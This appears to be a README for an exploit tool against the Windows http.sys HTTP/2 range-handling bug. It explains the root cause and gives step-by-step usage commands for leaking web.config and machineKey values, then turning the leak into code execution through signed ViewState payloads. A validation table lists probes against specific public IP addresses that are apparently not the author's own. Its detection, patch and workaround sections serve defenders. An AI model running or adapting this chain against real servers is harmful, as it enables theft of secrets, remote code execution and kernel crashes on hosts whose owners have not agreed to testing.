# IIS2Bleed — CVE-2026-145705

> `http.sys` HTTP/2 / HTTP/3 multipart-range out-of-bounds read → cached `web.config` + `machineKey` → RCE

![status](https://img.shields.io/badge/status-local%20proof%20passing-blueviolet)
![python](https://img.shields.io/badge/python-3.10%2B-blue)
![http2](https://img.shields.io/badge/transport-HTTP%2F2%20%2B%20h2-informational)
![scope](https://img.shields.io/badge/scope-authorized%20testing-red)

A proof-of-concept for the `http.sys` range-response bug that leaks bytes past the end of a
cached file over HTTP/2 and HTTP/3, and — when `web.config` contains an explicit
`<machineKey>` — turns that leak into code execution.

> **Authorized use only.** The over-read can bugcheck the host (`0x3B`, `0x12E`).
> Run this only against systems you own or have written permission to test.

---

## Contents

- [What it does](#what-it-does)
- [Root cause](#root-cause)
- [Exploit chain](#exploit-chain)
- [Preconditions](#preconditions)
- [Install](#install)
- [Usage](#usage)
- [Validation](#validation)
- [Safety rails and crash paths](#safety-rails-and-crash-paths)
- [Detection](#detection)
- [Affected builds and fixes](#affected-builds-and-fixes)
- [Testable lab checklist](#testable-lab-checklist)
- [Files](#files)
- [Credits](#credits)

---

## What it does

`iis2bleed_poc.py` is a single-file client that:

1. negotiates **TLS + ALPN `h2`** (IIS only serves HTTP/2 over TLS),
2. finds a public static file that IIS caches and that answers `Accept-Ranges: bytes`,
3. primes the file cache and pulls `web.config` in behind it through its 8.3 alias,
4. sends the two-range request that walks the stale range slot,
5. detects the signature `Content-Range: bytes N-(N-2)/size` (`end < start`),
6. recovers the exact over-read bytes and scans them for config markers.

No fabricated markers. Every byte reported came off the wire.

---

## Root cause

`http.sys` builds multipart `206 Partial Content` replies for HTTP/2 and HTTP/3 in
`UlPrepareParsedHeaderRangeResponse()`. That function snapshots the range count **before**
calling `UlAdjustRangesToContentSize()`, which removes unsatisfiable ranges and lowers the
real count. The builder's loop then walks one entry too many — the stale, un-cleared last
slot, which still holds a raw open-ended range.

```c
// http.sys — UlPrepareParsedHeaderRangeResponse (HTTP/2 + HTTP/3)
PHTTP_BYTE_RANGE Ranges = Request->Ranges;
ULONG RangeCount = Request->RangeCount;          // +0xa74 — loaded too early

Status = UlpCheckIfBypassRangeProcessing(Response, Request, &Bypass);
// inside: UlAdjustRangesToContentSize(): drops unsatisfiable ranges and
//         lowers Request->RangeCount — but not the local copy above

for (i = 0; i < RangeCount; i++) {               // still the old count
    for (/* each chunk overlapping Ranges[i] */) {
        UlpGenerateRangeResponseBoundary(..., &Ranges[i], ...);
        UlpDuplicateChunkRange(&Ranges[i], Chunk, ChunkOffset, &Part, &Last);
    }
}
```

`UlAdjustRangesToContentSize()` shifts survivors down and decrements the count, but never
clears the vacated slot:

```c
if (R[i].Start >= ContentLength) {        // unsatisfiable
    for (j = i + 1; j < Count; j++)
        R[j - 1] = R[j];                  // shift down
    Count--;                              // R[Count] keeps its old value
    continue;
}
```

State trace for `Range: bytes=<size>-,<N>-`:

| Stage | Slot 0 | Slot 1 | Count |
|---|---|---|---|
| Parsed | `{size, TO_EOF}` | `{N, TO_EOF}` | 2 |
| After adjustment | `{N, size − N}` | `{N, TO_EOF}` (stale) | 1 |
| Builder walks | part 1, normal | part 2, from the stale slot | 2 (local copy) |

`TO_EOF` is `0xFFFFFFFFFFFFFFFF`. In `UlpDuplicateChunkRange()` the end offset saturates, so
the trim to the chunk boundary keeps the **whole chunk length**:

```c
End = SatAdd(Range->Start, Range->Length);        // stale slot: End = ~0
if (ChunkOffset + ChunkLength < End) {
    NewLen = NewLen - End + ChunkLength + ChunkOffset;  // = ChunkLength
}
```

Part 2 starts at file offset `N` and runs `ChunkLength` (≈ file size) bytes, so its last `N`
bytes lie beyond the buffer. The part header exposes the wrap — http.sys prints
`Start + Length − 1` from the stale slot, and `Length = 2^64−1`, so the printed end is
`N − 2`:

```
Content-Range: bytes N-(N-2)/size
```

**That line is the success signature.** A healthy multipart reply always has `end >= start`.

HTTP/1.1 is not affected: `UlPrepareCacheMissRangeResponse()` reads the count *after* the
adjustment.

---

## Exploit chain

```mermaid
sequenceDiagram
    participant A as Client
    participant H as http.sys
    participant C as IIS file cache
    A->>H: GET /assets/logo.png (1)
    A->>H: GET /assets/logo.png (2) → cached
    A->>H: GET /WEB~1.CON ×2 → cached behind it, 404 returned
    A->>H: HTTP/2 Range: bytes=<size>-,<N>-
    H->>C: build multipart, walk stale slot
    C-->>H: file buffer + N bytes past EOF
    H-->>A: 206 Content-Range: bytes N-(N-2)/size
```

1. **Cache a public static file.** IIS adds a static file to its memory cache on the
   **second** hit. File must be ≤ 256 KB (default cache limit) and cache-eligible.
2. **Pull `web.config` in behind it.** Request filtering matches `web.config` by name and
   `.config` by extension; the 8.3 alias `WEB~1.CON` matches neither. IIS loads and caches
   the file, then rejects the short name with 404. Cache blocks are carved front-to-back,
   so `web.config` lands directly behind the previous file.
3. **Ask for two ranges over HTTP/2.** First range starts exactly at EOF → unsatisfiable →
   dropped. Second is open-ended → survives, gets clamped, and leaves the stale copy the
   builder still walks.
4. **Read past the buffer.** Part 2's tail is `N` bytes of heap metadata/padding, then
   `web.config`. The sweep varies `N` and vehicle size because heap alignment changes how
   much padding sits between the two blocks.
5. **Optional RCE.** A leaked explicit `<machineKey>` signs a `ViewState` payload that
   ASP.NET deserializes (`BinaryFormatter` / `ObjectStateFormatter`), giving command
   execution as the app-pool identity. Auto-generated keys live outside `web.config` — RCE
   needs an explicit `<machineKey>` element.

---

## Preconditions

### Memory disclosure (all IIS defaults)

| # | Condition | Notes |
|---|---|---|
| 1 | HTTP/2 or HTTP/3 enabled | Default for **HTTPS** sites on IIS 10. Cleartext HTTP/1.1 endpoints are not vulnerable. |
| 2 | `web.config` has an 8.3 short name | Short names are created by default on the system volume; disabling 8.3 later does not remove existing ones. |
| 3 | ASP.NET does not handle every request | `runAllManagedModulesForAllRequests` must not be `true`; otherwise ASP.NET rejects the short name before IIS caches the file. |

### Code execution

| # | Condition | Notes |
|---|---|---|
| 4 | Explicit `<machineKey>` in `web.config` | Auto-generated keys are not in the file. Connection strings still leak without one. |

Classic ASP.NET (`web.config` route) is in scope. ASP.NET Core is outside this route — no
machineKey, and its static files do not come from the IIS file cache. Other `http.sys`
applications that enable range processing on memory buffers are also affected.

---

## Install

```bash
git clonehttps://github.com/Khatim-Aly/IIS2Bleed-POC
cd iis2bleed
python -m venv .venv && . .venv/bin/activate   # Windows: .venv\Scripts\activate
pip install h2
```

`h2` 4.3.0 is the tested version. `curl` is not a substitute: common builds ship without
HTTP/2 support, and `nghttp2.org`-style endpoints decline multiplexed abuse.

---

## Usage

```bash
# 1. Can this endpoint speak HTTP/2 at all?
python iis2bleed_poc.py -t https://host --probe

# 2. Find a usable vehicle (public static file, 4 KB .. 256 KB, ranges on)
python iis2bleed_poc.py -t https://host --baseline

# 3. Does the 8.3 short name exist? (404 after two hits = cached)
python iis2bleed_poc.py -t https://host --shortname

# 4. Prime, then read past the file end
python iis2bleed_poc.py -t https://host --prime --vehicle /iisstart.png
python iis2bleed_poc.py -t https://host --leak  --vehicle /iisstart.png --oob 1024

# 5. Whole chain: probe -> baseline -> shortname -> prime -> N sweep -> markers
python iis2bleed_poc.py -t https://host --run

# 6. Offline proof that the parser and signature detector work
python iis2bleed_poc.py --selfcheck
```

| Flag | Meaning |
|---|---|
| `-t, --target` | `https://` URL, or `host[:port]` |
| `-p, --port` | override port |
| `--probe` | HTTP version / ALPN / server header / `Accept-Ranges` |
| `--baseline` | discover candidate vehicle files |
| `--shortname` | test 8.3 short names for cache-then-404 |
| `--prime` | 2× vehicle, 2× short name |
| `--leak` | the HTTP/2 two-range request |
| `--run` | full chain with an N sweep |
| `--vehicle` | force a public file (repeatable / comma list) |
| `--shortnames` | comma list, default `WEB~1.CON,WEB~2.CON` |
| `--oob` | over-read distance per request (default 1024, max 2048) |
| `--oob-sweep` | `N` values used by `--run` |
| `--attempts` | prime+leak rounds (default 2) |
| `--force` | lift the 4 KB / 2 KB rails (not recommended) |
| `--dry-run` | print the plan, send nothing |
| `--selfcheck` | offline parser/signature test |
| `--out` | directory for captured bytes (default `.`) |
| `-H, --header` | extra `Name: value` header, e.g. cookie or bearer token |
| `-v, --verbose` | verbose framing output |

`--leak` writes raw over-read bytes to `leak_<host>_<port>_<N>.bin` and prints hex/ASCII
plus a marker scan: `<configuration`, `<machineKey`, `validationKey=`, `decryptionKey=`,
`connectionString`.

### Example result

```
[vuln] alpn=h2 status=206 body=15605 reset=None
  part 1: bytes 1024-8191/8192         len=7168
  part 2: bytes 1024-1022/8192         len=8192
  signature: True
  oob bytes: 1024 (expected 1024)
  markers: ['<configuration', '</configuration>', '<system.web', 'machineKey', ...]
```

---

## Validation

Checked 2026-12-12. Every number came off the wire.

| Host | TLS / ALPN | HTTP/2 | Vehicle | 8.3 short name | Verdict |
|---|---|---|---|---|---|
| `58.27.215.66:80` | 443 closed | no | `/iisstart.png`, 98,757 B, ranges on | 404 twice | not reachable: h2c only, 1.1 immune |
| `14.195.180.45:8083` | TLS 1.2, ALPN none | no | `/favicon.ico` 25,214 B, `/logo.png` 13,770 B | not tested | not reachable |
| `103.178.113.58:82` | 443 closed | no | 302 on `/` | not tested | not reachable |
| `182.187.140.205:8090` | no TLS on 443/4443/8443/9443/10443 | no | not tested | not tested | not reachable |
| `14.194.123.215:443` | TLS 1.3, **ALPN h2** | yes | none anonymous — every path 401 | `/WEB~1.CON` → 401 twice | blocked by auth: `WWW-Authenticate: Negotiate, NTLM` |

### PoC validation (offline + real h2)

| Test | What it proves | Result |
|---|---|---|
| `--selfcheck` | multipart parser, `end == start − 2` wrap, over-read slicing, marker scan | **PASS** |
| `h2_harness.py` | full client stack over TLS + ALPN h2: real HEADERS/DATA frames, 15,605-byte multipart body, exact 1,024 over-read bytes recovered, markers found | **PASS** |
| `h2_harness.py /safe` | no false positive on a normal `206` (`bytes 0-1023/8192`) | **PASS** |
| `14.194.123.215:443` | TLS 1.3 + ALPN `h2` negotiated against live IIS; 401 parsed | **PASS (transport)** |
| `58.27.215.66` control | the same two-range string is inert over HTTP/1.1 | **PASS (immunity)** |

### Control experiment (bug boundary, live)

```
GET /iisstart.png HTTP/1.1
Range: bytes=98757-,1024-
```

```
HTTP/1.1 206 Partial Content
Content-Range: bytes 1024-98756/98757
```

One range, one part, `end > start`. The unsatisfiable range was dropped and the count was
read *after* the adjustment. That is the HTTP/1.1 immunity proof.

### Open item

The vulnerable `http.sys` itself is the only unproven link: no reachable lab currently
combines `h2` with anonymous access to a 4 KB+ static file. `14.194.123.215` is the only
lab that can deliver the trigger and it dies at Windows auth before the file cache:

- `/web.config` → 404 (request filtering)
- `/WEB~1.CON` → 401 twice
- `/iisstart.htm`, `/iisstart.png`, `/favicon.ico` → 401

Provide credentials via `-H` (cookie/bearer) or an anonymous static path, or stand up a
second HTTPS binding with anonymous access to one static file ≥ 4 KB.

---

## Safety rails and crash paths

The over-read can take the host down. Two distinct bugchecks:

| Trigger | Bugcheck | Cause |
|---|---|---|
| Part ≤ 2 KB reaching uncommitted memory | `0x3B SYSTEM_SERVICE_EXCEPTION` | small parts are copied into a kernel buffer; abort path dereferences an empty MDL |
| Response built from the kernel fragment cache | `0x12E INVALID_MDL_RANGE` | `IoBuildPartialMdl` asked for a range outside the source MDL |

Rails enforced by this PoC:

- refuse a vehicle smaller than **4096 bytes**,
- cap `N` at **2048 bytes** per request,
- never act without an explicit action flag (`--prime`, `--leak`, `--run`),
- `--dry-run` prints the plan and sends nothing.

These reduce risk; they do not make the bug safe. A large `N` can still hit uncommitted
memory and abort the stream.

---

## Detection

**On the wire:** any `206` whose `multipart/byteranges` part carries `end < start`:

```
Content-Range: bytes 4096-4094/8192
```

**In IIS logs:**

- `404` for 8.3 short names (`WEB~1.CON`, `MACHIN~1.CON`, …) from one client. The short
  name that exists logs Win32 status `0`; guesses log `2`.
- Followed by `206` replies to the **same client**. That pairing is the attack.
- `404.7` = split config by real name; `404.3` = backup file; `404.5` = blocked by `~`.

**Non-indicators:** a plain 404 on `/WEB~1.CON`; `Accept-Ranges: bytes` on its own.

---

## Affected builds and fixes

`http.sys` builds examined and confirmed vulnerable:

| Build | Product |
|---|---|
| 10.0.20348.4294 | Windows Server 2022, October 2025 |
| 10.0.20348.5866 | Windows Server 2022, November 2026 |
| 10.0.26100.7309 | Windows Server 2025, December 2025 |
| 10.0.26100.9974 | Windows 11 24H2, November 2026 (KB5132061) |
| 10.0.29712.1000 | Windows 11 Insider Preview, Canary |

Versions not listed were not examined — not cleared.

Fixes (2026-12-08):

| KB | Product |
|---|---|
| KB5134635 | Windows Server 2025 (26100.34029) |
| KB5133464 | Windows Server 2022 (20348.6016) |
| KB5134640 | Windows Server 2019 / 1809 (17763.9623) |
| KB5135566 | Windows 11 24H2 / 25H2 / 26H2 |
| KB5135564 | Windows 11 26H1 |
| KB5134642 | Windows 10 21H2 / 22H2 |

Windows Server 2016 is not in the published list.

**Workaround:** disable HTTP/2 and HTTP/3 in `http.sys`. That is the only complete
mitigation — 8.3 stripping helps only for files created afterwards, and existing short
names persist until `fsutil 8dot3name strip` runs on the folder. After patching, rotate any
exposed machineKey.

---

## Testable lab checklist

1. HTTPS binding with **ALPN h2** on an accessible port.
2. **Anonymous** access to a static file between 4 KB and 256 KB that answers
   `Accept-Ranges: bytes` (e.g. `/iisstart.png`).
3. `web.config` with an existing 8.3 short name; `runAllManagedModulesForAllRequests` not
   `true`.
4. For the RCE stage only: an explicit `<machineKey>` in `web.config`.

Then:

```bash
python iis2bleed_poc.py -t https://host --run
```

---

## Files

| File | Purpose |
|---|---|
| `iis2bleed_poc.py` | the PoC (probe, baseline, shortname, prime, leak, run, selfcheck) |
| `h2_harness.py` | local TLS + ALPN h2 server that serves a real wrapped multipart `206` |
| `tls_scan.py` | ALPN / TLS probe used for the lab table |
| `repair_tail.py` | one-off byte-repair utility for the PoC source (kept for history) |

---

## Credits

- Discovery: Pietro Foroni (HWG Sababa)
- Exploit development: Daniele Farronato (HWG Sababa), Alessio Dalla Piazza (Equixly)
- Fix: Microsoft security updates, 2026-12-08

## Legal

Provided for authorized security testing, research, and education. You are responsible for
complying with the laws of your jurisdiction and for obtaining permission before testing any
system. The authors accept no liability for misuse or damage.
